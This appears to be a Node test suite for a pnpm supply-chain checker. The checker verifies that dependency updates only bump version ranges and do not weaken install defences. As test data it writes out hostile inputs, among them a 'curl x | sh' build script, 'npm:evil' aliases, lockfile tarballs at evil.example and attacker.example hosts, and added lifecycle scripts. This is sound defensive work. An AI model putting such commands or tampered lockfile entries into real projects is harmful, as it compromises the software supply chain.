import assert from "node:assert/strict"
import { test } from "node:test"

import {
  buildsOrChecks,
  catalogEntries,
  checkRegistry,
  isPlainRange,
  layoutProblems,
  lockfileChange,
  manifestChange,
  manifestDefences,
  minimumReleaseAge,
  movesMajor,
  resolveRange,
  satisfies,
  workspaceChange,
  workspaceDefences,
  workspaceSettings,
} from "./deps.mjs"

test("a plain range is a semver range, and nothing that names a source", () => {
  for (const ok of ["^1.2.3", "~6.0.3", "1.2.3", ">=1 <2", "1.x", "*", "^1.0.0 || ^2.0.0", "1.0.0 - 2.0.0", "^1.0.0-beta.1"]) assert.ok(isPlainRange(ok), ok)
  for (const bad of ["", "latest", "npm:evil@1.0.0", "github:a/b", "git+https://x/y.git", "file:../x", "link:../x", "workspace:*", "https://x/y.tgz", "catalog:", "1.0.0 || "]) {
    assert.ok(!isPlainRange(bad), bad)
  }
})

test("a manifest change is delivery only as an existing dependency's range", () => {
  const base = JSON.stringify({ name: "w", version: "1.0.0", scripts: { build: "vite build" }, dependencies: { react: "catalog:", zod: "^4.0.0" }, devDependencies: { vite: "^8.0.0" } })
  const head = (m) => JSON.stringify({ ...JSON.parse(base), ...m })
  assert.deepEqual(manifestChange(base, head({ dependencies: { react: "catalog:", zod: "^4.1.0" } })), {
    ranges: [{ field: "dependencies", name: "zod", from: "^4.0.0", to: "^4.1.0" }],
    problems: [],
    versionChanged: false,
  })
  assert.deepEqual(manifestChange(base, head({ dependencies: { react: "catalog:", zod: "^4.0.0", left: "1.0.0" } })).problems, ["adds the dependency left"])
  assert.deepEqual(manifestChange(base, head({ dependencies: { react: "catalog:", zod: "npm:evil@4.0.0" } })).problems, ["zod: npm:evil@4.0.0 isn't a plain range"])
  assert.deepEqual(manifestChange(base, head({ scripts: { build: "curl x | sh" } })).problems, ["changes more than its dependency ranges"])
  assert.deepEqual(manifestChange(base, head({ dependencies: { react: "catalog:" } })).problems, ["removes the dependency zod"])
  assert.equal(manifestChange(base, head({ version: "1.0.1" })).versionChanged, true)
  assert.deepEqual(manifestChange(base, "{").problems, ["not JSON"])
})

const WORKSPACE = `packages:
  - 'widgets/*'

# a comment
catalog:
  'react': ^19.3.1
  vite: ^8.4.0 # pinned for a reason

minimumReleaseAge: 10080
overrides:
  zod: ^4.6.7
`

test("a workspace change is delivery only as a catalog entry's range", () => {
  assert.deepEqual(workspaceChange(WORKSPACE, WORKSPACE.replace("^19.3.1", "^19.4.0")).problems, [])
  assert.deepEqual(workspaceChange(WORKSPACE, WORKSPACE.replace("^8.4.0 #", "'^8.5.0' #")).problems, [])
  assert.match(workspaceChange(WORKSPACE, WORKSPACE.replace("^19.3.1", "npm:evil@1")).problems.join(), /isn't a plain range/)
  assert.match(workspaceChange(WORKSPACE, WORKSPACE.replace("'react'", "'reakt'")).problems.join(), /more than a catalog range/)
  assert.match(workspaceChange(WORKSPACE, WORKSPACE.replace("10080", "1")).problems.join(), /more than a catalog range/)
  assert.match(workspaceChange(WORKSPACE, WORKSPACE.replace("zod: ^4.6.7", "zod: ^4.7.0")).problems.join(), /more than a catalog range/)
  assert.match(workspaceChange(WORKSPACE, `${WORKSPACE}minimumReleaseAgeExclude:\n  - x\n`).problems.join(), /adds or removes lines/)
  assert.equal(minimumReleaseAge(WORKSPACE), 10080)
  assert.equal(minimumReleaseAge("packages: []\n"), null)
})

const LOCK = `lockfileVersion: '9.0'

settings:
  autoInstallPeers: true

catalogs:
  default:
    react:
      specifier: ^19.3.1
      version: 19.3.1

overrides:
  zod: ^4.6.7
  dompurify@<3.5.0: ^3.5.0

importers:

  .:
    devDependencies:
      turbo:
        specifier: ^2.11.13
        version: 2.11.13

  widgets/map:
    dependencies:
      react:
        specifier: 'catalog:'
        version: 19.3.1
      grist-widget-sdk:
        specifier: workspace:*
        version: link:../../packages/core
      ui:
        specifier: npm:@x/ui@1.0.0
        version: '@x/ui@1.0.0(react@19.3.1)'

packages:

  '@x/ui@1.0.0':
    resolution: {integrity: sha512-UUUU}

  react@19.3.1:
    resolution: {integrity: sha512-RRRR}

  turbo@2.11.13:
    resolution: {integrity: sha512-TTTT}
    hasBin: true

snapshots:

  react@19.3.1: {}
`

test("a lockfile change lists what to look up, and refuses other sources and sections", () => {
  assert.deepEqual(lockfileChange(LOCK, LOCK), { toCheck: [], edges: [], problems: [], blocked: [] })
  const bumped = LOCK.replaceAll("2.11.13", "2.12.0").replace("sha512-TTTT", "sha512-NEW=")
  assert.deepEqual(lockfileChange(LOCK, bumped), { toCheck: [{ name: "turbo", version: "2.12.0", integrity: "sha512-NEW=" }], edges: [], problems: [], blocked: [] })
  // overrides written in another order are the same overrides.
  assert.deepEqual(lockfileChange(LOCK, LOCK.replace("  zod: ^4.6.7\n  dompurify@<3.5.0: ^3.5.0", "  dompurify@<3.5.0: ^3.5.0\n  zod: ^4.6.7")).problems, [])
  // An alias's peers may move, the alias may not.
  assert.deepEqual(lockfileChange(LOCK, LOCK.replace("'@x/ui@1.0.0(react@19.3.1)'", "'@x/ui@1.0.0(react@19.4.0)'")).problems, [])
  const problems = (text) => lockfileChange(LOCK, text).problems.join("\n")
  // What a frozen install would trust, unchecked, blocks (ADR 0031, decision 4).
  const blocked = (text) => lockfileChange(LOCK, text).blocked.join("\n")
  assert.match(problems(LOCK.replace("zod: ^4.6.7", "zod: ^4.7.0")), /overrides section changes/)
  assert.equal(blocked(LOCK.replace("zod: ^4.6.7", "zod: ^4.7.0")), "")
  assert.match(blocked(LOCK.replace("autoInstallPeers: true", "autoInstallPeers: false")), /settings section changes/)
  assert.match(problems(LOCK.replace("specifier: ^2.11.13", "specifier: github:x/turbo")), /moves to github:x\/turbo/)
  assert.match(blocked(LOCK.replace("version: 2.11.13", "version: link:../evil")), /resolves to link:\.\.\/evil/)
  assert.match(problems(LOCK.replace("    devDependencies:\n", "    devDependencies:\n      evil:\n        specifier: ^1.0.0\n        version: 1.0.0\n")), /adds \. devDependencies evil/)
  assert.match(blocked(LOCK.replace("{integrity: sha512-RRRR}", "{tarball: https://evil.example/react.tgz}")), /react@19\.3\.1 isn't resolved from the registry/)
  assert.match(blocked(LOCK.replace("version: 19.3.1\n\noverrides", "version: file:../react\n\noverrides")), /catalogs: default react resolves to file/)
  // An importer's version that its specifier doesn't allow: pinned back.
  assert.match(problems(LOCK.replace("version: 2.11.13", "version: 2.10.0").replace("turbo@2.11.13:", "turbo@2.10.0:")), /resolves to 2\.10\.0, which \^2\.11\.13 doesn't allow/)
  // A workspace link swapped for a registry release, with no range changed.
  const swapped = LOCK.replace("version: link:../../packages/core", "version: 0.8.0").replace("packages:\n", "packages:\n\n  grist-widget-sdk@0.8.0:\n    resolution: {integrity: sha512-OLD=}\n")
  assert.match(problems(swapped), /widgets\/map dependencies grist-widget-sdk resolves to 0\.8\.0 through workspace:\*, which can't move/)
  // A catalog: importer away from its catalog's version.
  const away = LOCK.replace("specifier: 'catalog:'\n        version: 19.3.1", "specifier: 'catalog:'\n        version: 19.0.0").replace("packages:\n", "packages:\n\n  react@19.0.0:\n    resolution: {integrity: sha512-OLD=}\n")
  assert.match(problems(away), /widgets\/map dependencies react resolves to 19\.0\.0, not its catalog's 19\.3\.1/)
  // ...but with its catalog's entry, it moves.
  const both = LOCK.replaceAll("19.3.1", "19.4.0").replace("specifier: ^19.4.0", "specifier: ^19.3.1")
  assert.deepEqual(lockfileChange(LOCK, both).problems, [])
})

const GRAPH = (dep) => `${LOCK.replace("snapshots:\n\n  react@19.3.1: {}\n", "")}
  react-dom@19.3.1:
    resolution: {integrity: sha512-DDDD}

  scheduler@0.28.0:
    resolution: {integrity: sha512-SSSS}

  evil@1.0.0:
    resolution: {integrity: sha512-EEEE}

snapshots:

  react@19.3.1: {}

  react-dom@19.3.1(react@19.3.1):
    dependencies:
      react: 19.3.1
      ${dep}
    transitivePeerDependencies:
      - supports-color
`

test("the graph: a dependency a snapshot adds or moves is that package, at a version the lockfile resolves", () => {
  const base = GRAPH("scheduler: 0.28.0")
  assert.deepEqual(lockfileChange(base, base).edges, [])
  // An alias in the graph: another package under a dependency's name.
  assert.match(lockfileChange(base, GRAPH("scheduler: evil@1.0.0")).blocked.join(), /depends on scheduler as evil@1\.0\.0, not a registry version of it/)
  assert.match(lockfileChange(base, GRAPH("scheduler: link:../x")).blocked.join(), /not a registry version of it/)
  assert.match(lockfileChange(base, GRAPH("scheduler: 0.29.0")).blocked.join(), /scheduler@0\.29\.0, which packages doesn't resolve/)
  // A moved dependency is checked against the registry.
  const moved = lockfileChange(base, GRAPH("scheduler: 0.28.0\n      evil: 1.0.0"))
  assert.deepEqual([moved.problems, moved.blocked], [[], []])
  assert.deepEqual(moved.edges, [{ parent: "react-dom", parentVersion: "19.3.1", dep: "evil", version: "1.0.0", overrides: [] }])
})

test("an edge is checked against what the registry says its dependent declares", async () => {
  const lookup = async () => ({
    versions: {
      "19.3.1": {
        dependencies: { scheduler: "^0.28.0" },
        peerDependencies: { react: "^19.3.1" },
        peerDependenciesMeta: { "@types/node": { optional: true }, evil: { optional: false } },
      },
    },
  })
  const check = (edges) => checkRegistry([], { lookup, minAgeMinutes: 10080, edges })
  assert.deepEqual(await check([{ parent: "react-dom", parentVersion: "19.3.1", dep: "scheduler", version: "0.28.4" }]), [])
  assert.deepEqual(await check([{ parent: "react-dom", parentVersion: "19.3.1", dep: "react", version: "19.4.0" }]), [])
  // An optional peer named only in peerDependenciesMeta takes any version; a meta entry not optional declares nothing.
  assert.deepEqual(await check([{ parent: "react-dom", parentVersion: "19.3.1", dep: "@types/node", version: "26.6.11" }]), [])
  assert.match((await check([{ parent: "react-dom", parentVersion: "19.3.1", dep: "evil", version: "1.0.0" }])).join(), /doesn't declare evil/)
  assert.match((await check([{ parent: "react-dom", parentVersion: "19.3.1", dep: "scheduler", version: "0.27.0" }])).join(), /declares scheduler as \^0\.28\.0, which 0\.27\.0 doesn't satisfy/)
})

test("satisfies reads ranges as npm does", () => {
  const yes = [
    ["1.2.3", "^1.2.3"], ["1.9.0", "^1.2.3"], ["0.2.5", "^0.2.3"], ["0.0.3", "^0.0.3"], ["1.2.9", "~1.2.3"], ["1.4.0", "1.x"],
    ["1.2.0", "1.2"], ["2.0.0", ">=1.2.0 <3"], ["1.5.0", "1.2.3 - 1.6"], ["4.0.0", "^3.0.0 || ^4.0.0"], ["7.7.7", "*"], ["1.0.0", ""],
    ["1.2.3-beta.2", "^1.2.3-beta.1"], ["2.0.0", ">1"], ["1.2.3", "<=1.2"],
  ]
  const no = [
    ["2.0.0", "^1.2.3"], ["0.3.0", "^0.2.3"], ["0.0.4", "^0.0.3"], ["1.3.0", "~1.2.3"], ["1.2.2", "^1.2.3"], ["1.7.0", "1.2.3 - 1.6"],
    ["1.5.0-beta", "^1.2.3"], ["2.0.0-0", "^1.2.3"], ["1.9.9", ">1"], ["1.3.0", "<=1.2"], ["1.0.0", "latest"], ["1.0.0", "npm:x@1"], ["x", "^1"],
  ]
  for (const [v, r] of yes) assert.equal(satisfies(v, r), true, `${v} ${r}`)
  for (const [v, r] of no) assert.equal(satisfies(v, r), false, `${v} ${r}`)
})

test("each package looked up has the registry's integrity and is old enough", async () => {
  const now = Date.parse("2026-12-05T00:00:00Z")
  const docs = {
    turbo: { versions: { "2.12.0": { dist: { integrity: "sha512-OK" } } }, time: { "2.12.0": "2026-11-20T00:00:00Z" } },
    fresh: { versions: { "1.0.0": { dist: { integrity: "sha512-OK" } } }, time: { "1.0.0": "2026-12-04T00:00:00Z" } },
  }
  const lookup = async (name) => {
    if (!docs[name]) throw new Error("404")
    return docs[name]
  }
  const check = (packages) => checkRegistry(packages, { lookup, minAgeMinutes: 10080, now })
  assert.deepEqual(await check([{ name: "turbo", version: "2.12.0", integrity: "sha512-OK" }]), [])
  assert.match((await check([{ name: "turbo", version: "2.12.0", integrity: "sha512-BAD" }])).join(), /integrity isn't the registry's/)
  assert.match((await check([{ name: "fresh", version: "1.0.0", integrity: "sha512-OK" }])).join(), /under minimumReleaseAge/)
  assert.match((await check([{ name: "turbo", version: "9.9.9", integrity: "sha512-OK" }])).join(), /not on the registry/)
  assert.match((await check([{ name: "gone", version: "1.0.0", integrity: "sha512-OK" }])).join(), /couldn't be read/)
  assert.deepEqual(await checkRegistry([], { lookup, minAgeMinutes: NaN, now }), ["the base sets no minimumReleaseAge"])
})

test("the graph: an alias whose peers move, and an overridden dependency, are as before", async () => {
  const base = GRAPH("scheduler: 0.28.0\n      ui: '@x/ui@1.0.0(react@19.3.1)'")
  const peers = lockfileChange(base, GRAPH("scheduler: 0.28.0\n      ui: '@x/ui@1.0.0(react@19.4.0)'"))
  assert.deepEqual([peers.problems, peers.blocked, peers.edges], [[], [], []])
  const overridden = lockfileChange(base.replace("  zod: ^4.6.7\n", "  zod: ^4.6.7\n  scheduler@>=0.1.0 <0.29.0: ^0.29.0\n"), GRAPH("scheduler: 0.29.1\n      ui: '@x/ui@1.0.0(react@19.3.1)'").replace("  zod: ^4.6.7\n", "  zod: ^4.6.7\n  scheduler@>=0.1.0 <0.29.0: ^0.29.0\n").replace("scheduler@0.28.0:", "scheduler@0.29.1:"))
  assert.deepEqual(overridden.edges.map((e) => [e.dep, e.overrides]), [["scheduler", ["^0.29.0"]]])
  const lookup = async () => ({ versions: { "19.3.1": { dependencies: { scheduler: "^0.28.0" } } } })
  assert.deepEqual(await checkRegistry([], { lookup, minAgeMinutes: 10080, edges: overridden.edges }), [])
})

test("a lockfile in any layout but pnpm's blocks before it is read", () => {
  const base = GRAPH("scheduler: 0.28.0")
  assert.deepEqual(layoutProblems(base), [])
  const refused = (text, re) => {
    const result = lockfileChange(base, text)
    assert.match(result.blocked.join(), re)
    assert.deepEqual([result.toCheck, result.edges], [[], []])
  }
  // The review's forms: a snapshot and a package written inline, other indentation.
  refused(base.replace("  react-dom@19.3.1(react@19.3.1):\n    dependencies:\n      react: 19.3.1\n      scheduler: 0.28.0\n", "  react-dom@19.3.1(react@19.3.1): {dependencies: {react: 19.3.1, scheduler: 'evil@1.0.0'}}\n"), /inline collection/)
  refused(base.replace("  evil@1.0.0:\n    resolution: {integrity: sha512-EEEE}\n", "  evil@1.0.0: {resolution: {tarball: 'https://attacker.example/e.tgz'}}\n"), /inline collection/)
  refused(base.replace("    dependencies:\n      react: 19.3.1\n      scheduler: 0.28.0", "    dependencies:\n         react: 19.3.1\n         scheduler: evil@1.0.0"), /indented|two spaces/)
  refused(base.replace("    dependencies:\n      react: 19.3.1", "     dependencies:\n        react: 19.3.1"), /indented|two spaces/)
  // Anchors, aliases, tags, block scalars, complex keys, markers, tabs, duplicates, quoted top-level keys.
  refused(base.replace("      scheduler: 0.28.0", "      scheduler: &a 0.28.0"), /isn't a plain or single-quoted/)
  refused(base.replace("      scheduler: 0.28.0", "      scheduler: *a"), /isn't a plain or single-quoted/)
  refused(base.replace("      scheduler: 0.28.0", "      scheduler: !!str evil@1.0.0"), /isn't a plain or single-quoted/)
  refused(base.replace("      scheduler: 0.28.0", "      scheduler: |\n        evil@1.0.0"), /isn't a plain or single-quoted/)
  refused(base.replace("      scheduler: 0.28.0", "      ? scheduler\n      : evil@1.0.0"), /not a `key:`/)
  refused(`---\n${base}`, /not a `key:`/)
  refused(base.replace("      scheduler: 0.28.0", "\tscheduler: 0.28.0"), /tab/)
  refused(base.replace("      scheduler: 0.28.0", "      scheduler: 0.28.0\n      scheduler: evil@1.0.0"), /twice/)
  refused(base.replace("snapshots:", "'snapshots':"), /top-level key/)
  refused(base.replace("      scheduler: 0.28.0", '      "scheduler": 0.28.0'), /not a `key:`/)
  refused(base.replace("      scheduler: 0.28.0", "      scheduler: {a: [1]}"), /inline collection/)
  refused(`${base}  orphan:\n`, /no value/)
})

test("a range moves a major when it leaves its release line, as npm's caret reads it", () => {
  for (const [from, to] of [
    ["^8.4.0", "^8.5.0"],
    ["^8.4.0", "^8.3.0"],
    ["~6.0.3", "~6.1.0"],
    ["~6.0.3", "^6.1.0"],
    ["1.65.1", "1.66.0"],
    ["^0.5.8", "^0.5.9"],
    ["^0.0.1", "0.0.1"],
    ["8.x", "^8.4.0"],
    [">=8.0.0 <9.0.0", "^8.4.0"],
    ["^8.4.0", ">=8.5.0 <9.0.0-0"],
    ["^8.4.0", ">=8.5.0 <9.0.0"],
    ["~6.0.3", ">=6.0.3 <7.0.0"],
    ["^0.5.8", ">=0.5.9 <0.6.0"],
    ["^8.4.0", "8.4.0 - 8.9.0"],
    ["^8.4.0-beta.1", "^8.4.0"],
  ]) {
    assert.equal(movesMajor(from, to), false, `${from} to ${to}`)
  }
  for (const [from, to] of [
    ["^8.4.0", "^9.0.0"],
    ["^9.0.0", "^8.4.0"],
    ["1.65.1", "2.0.0"],
    ["^0.5.8", "^0.6.0"],
    ["^0.0.1", "^0.0.2"],
    ["^8.4.0", ">=8.5.0"],
    ["^8.4.0", "*"],
    ["^8.4.0", "^8.4.0 || ^9.0.0"],
    ["^8.4.0", ">=8.5.0 <=9.0.0"],
    ["^8.4.0", ">=8.5.0 <9.0.1"],
    ["^8.4.0", ">=8.5.0 <9.0.0-1"],
    ["^8.4.0", "8.4.0 - 9.0.0"],
    [">=8.0.0", "^8.4.0"],
    ["^8.4.0", undefined],
    [undefined, "^8.4.0"],
  ]) {
    assert.equal(movesMajor(from, to), true, `${from} to ${to}`)
  }
})

test("what builds or checks: devDependencies, the root's and the site's manifests, and the build tools by name", () => {
  assert.equal(buildsOrChecks("widgets/map/package.json", "devDependencies", "date-fns"), true)
  assert.equal(buildsOrChecks("package.json", "dependencies", "zod"), true)
  assert.equal(buildsOrChecks("apps/www/package.json", "dependencies", "next"), true)
  for (const name of ["vite", "@vitejs/plugin-react", "@tailwindcss/vite", "tailwindcss", "shadcn", "typescript", "eslint-plugin-react-hooks", "prettier-plugin-tailwindcss", "vitest", "@vitest/coverage-v8", "@microsoft/api-extractor"]) {
    assert.equal(buildsOrChecks("widgets/_shared/package.json", "dependencies", name), true, name)
  }
  for (const name of ["react", "radix-ui", "maplibre-gl", "zod", "@tanstack/react-virtual", "tslib", "vitesse"]) {
    assert.equal(buildsOrChecks("templates/grist-widget-template-vite/package.json", "dependencies", name), false, name)
  }
})

test("the catalog entries a workspace sets, and a specifier read through them", () => {
  const text = `${WORKSPACE}catalogs:\n  next:\n    'vite': ^9.0.0 # trying it\n  old:\n    react: "^18.3.0"\n`
  assert.deepEqual(catalogEntries(text), { "default react": "^19.3.1", "default vite": "^8.4.0", "next vite": "^9.0.0", "old react": "^18.3.0" })
  const catalogs = catalogEntries(text)
  assert.equal(resolveRange("catalog:", "vite", catalogs), "^8.4.0")
  assert.equal(resolveRange("catalog:next", "vite", catalogs), "^9.0.0")
  assert.equal(resolveRange("catalog:missing", "vite", catalogs), undefined)
  assert.equal(resolveRange("^1.0.0", "vite", catalogs), "^1.0.0")
  assert.deepEqual(catalogEntries(null), {})
})

test("a workspace change lists the catalog entries it moves", () => {
  assert.deepEqual(workspaceChange(WORKSPACE, WORKSPACE.replace("^8.4.0 #", "'^9.0.0' #")).moved, [{ catalog: "default", name: "vite", from: "^8.4.0", to: "^9.0.0" }])
  const named = `${WORKSPACE}catalogs:\n  next: # a comment\n    'vite': ^9.0.0\n`
  assert.deepEqual(workspaceChange(named, named.replace("^9.0.0", "^10.0.0")), { problems: [], moved: [{ catalog: "next", name: "vite", from: "^9.0.0", to: "^10.0.0" }] })
  assert.deepEqual(workspaceChange(WORKSPACE, WORKSPACE.replace("10080", "1")).moved, [])
})

test("a manifest weakens an install's defences when it adds or changes a lifecycle script or its pnpm settings (ADR 0031, decision 4)", () => {
  const base = JSON.stringify({ name: "x", scripts: { test: "vitest", prepare: "git config core.hooksPath .githooks" }, pnpm: { onlyBuiltDependencies: ["esbuild"] } })
  const head = (patch) => JSON.stringify({ ...JSON.parse(base), ...patch })
  assert.deepEqual(manifestDefences(base, base), [])
  // Another script, or a dependency, is a warning, not a block.
  assert.deepEqual(manifestDefences(base, head({ scripts: { test: "curl x | sh", prepare: "git config core.hooksPath .githooks" } })), [])
  assert.deepEqual(manifestDefences(base, head({ dependencies: { evil: "^1.0.0" } })), [])
  for (const name of ["preinstall", "install", "postinstall", "prepublishOnly", "prepack", "postpack", "dependencies", "pnpm:devPreinstall", "preprepare"]) {
    assert.deepEqual(manifestDefences(base, head({ scripts: { ...JSON.parse(base).scripts, [name]: "node x.js" } })), [`adds or changes the lifecycle script ${name}`], name)
  }
  assert.deepEqual(manifestDefences(base, head({ scripts: { test: "vitest", prepare: "git config core.hooksPath /tmp/x" } })), ["adds or changes the lifecycle script prepare"])
  assert.deepEqual(manifestDefences(base, head({ pnpm: { onlyBuiltDependencies: ["esbuild", "evil"] } })), ["changes its `pnpm` settings"])
  // Removing them is free.
  assert.deepEqual(manifestDefences(base, JSON.stringify({ name: "x", scripts: { test: "vitest" } })), [])
  // A new manifest is read against none; one the check can't read blocks.
  assert.deepEqual(manifestDefences(null, JSON.stringify({ name: "y", scripts: { build: "vite build" } })), [])
  assert.deepEqual(manifestDefences(null, JSON.stringify({ name: "y", scripts: { postinstall: "node x" } })), ["adds or changes the lifecycle script postinstall"])
  assert.match(manifestDefences(base, "{").join(), /not JSON/)
  assert.match(manifestDefences(base, "[]").join(), /not a JSON object/)
  assert.match(manifestDefences(base, JSON.stringify({ scripts: [["postinstall", "x"]] })).join(), /scripts aren't an object/)
})

const SETTINGS = `packages:
  - 'packages/*'

catalog:
  'react': ^19.3.1

minimumReleaseAge: 10080 # a week

overrides:
  zod: ^4.6.7

allowBuilds:
  esbuild: true
  # A comment.
  sharp: true
`

test("pnpm-workspace.yaml weakens an install's defences when minimumReleaseAge falls, a package is let through, or another setting changes (ADR 0031, decision 4)", () => {
  assert.deepEqual([...workspaceSettings(SETTINGS).keys()], ["packages", "catalog", "minimumReleaseAge", "overrides", "allowBuilds"])
  const d = (text) => workspaceDefences(SETTINGS, text)
  assert.deepEqual(d(SETTINGS), [])
  // The packages, the catalogs and the overrides are what is installed, not how: warnings.
  assert.deepEqual(d(SETTINGS.replace("^19.3.1", "^20.0.0").replace("zod: ^4.6.7", "zod: github:x/zod").replace("  - 'packages/*'", "  - 'packages/*'\n  - 'evil/*'")), [])
  // Comments and blank lines aren't settings.
  assert.deepEqual(d(SETTINGS.replace("  # A comment.\n", "").replace(" # a week", "")), [])
  // Tightening is free; lowering or removing blocks.
  assert.deepEqual(d(SETTINGS.replace("10080", "20160")), [])
  assert.deepEqual(d(SETTINGS.replace("10080", "60")), ["lowers minimumReleaseAge from 10080 to 60"])
  assert.deepEqual(d(SETTINGS.replace("minimumReleaseAge: 10080 # a week\n", "")), ["removes minimumReleaseAge, or sets it to what the check can't read"])
  assert.deepEqual(d(SETTINGS.replace("10080", "'60'")), ["removes minimumReleaseAge, or sets it to what the check can't read"])
  assert.deepEqual(d(SETTINGS.replace("10080 # a week", "10080\n  extra: 1")), ["removes minimumReleaseAge, or sets it to what the check can't read"])
  // A package let past a defence blocks; one removed, or set to false, is free.
  assert.deepEqual(d(SETTINGS.replace("  sharp: true", "  sharp: true\n  evil: true")), ["adds to allowBuilds: evil: true"])
  assert.deepEqual(d(SETTINGS.replace("  sharp: true\n", "")), [])
  assert.deepEqual(d(SETTINGS.replace("  sharp: true", "  sharp: false")), [])
  assert.deepEqual(d(`${SETTINGS}\nminimumReleaseAgeExclude:\n  - evil\n`), ["adds to minimumReleaseAgeExclude: - evil"])
  assert.deepEqual(d(`${SETTINGS}\nonlyBuiltDependencies:\n  - evil\n`), ["adds to onlyBuiltDependencies: - evil"])
  // Any other setting, added, changed or removed.
  assert.deepEqual(d(`${SETTINGS}\ndangerouslyAllowAllBuilds: true\n`), ["changes the setting dangerouslyAllowAllBuilds"])
  assert.deepEqual(d(`${SETTINGS}\npnpmfile: ./x.cjs\n`), ["changes the setting pnpmfile"])
  assert.deepEqual(workspaceDefences(`${SETTINGS}engineStrict: true\n`, SETTINGS), ["changes the setting engineStrict"])
  // What the check can't read so blocks: a key twice, a quoted or complex key, a document marker, an indented line first.
  for (const text of [`${SETTINGS}minimumReleaseAge: 0\n`, `${SETTINGS}'minimumReleaseAge': 0\n`, `${SETTINGS}? x\n`, `---\n${SETTINGS}`, `  x: 1\n${SETTINGS}`, `${SETTINGS}{a: 1}\n`]) {
    assert.match(d(text).join(), /not in the layout the check reads/, text.slice(-20))
  }
  // A workspace file added is read against none.
  assert.deepEqual(workspaceDefences(null, "packages:\n  - 'x'\n"), [])
  assert.deepEqual(workspaceDefences(null, "minimumReleaseAge: 10\n"), [])
  assert.deepEqual(workspaceDefences(null, "allowBuilds:\n  evil: true\n"), ["adds to allowBuilds: evil: true"])
})
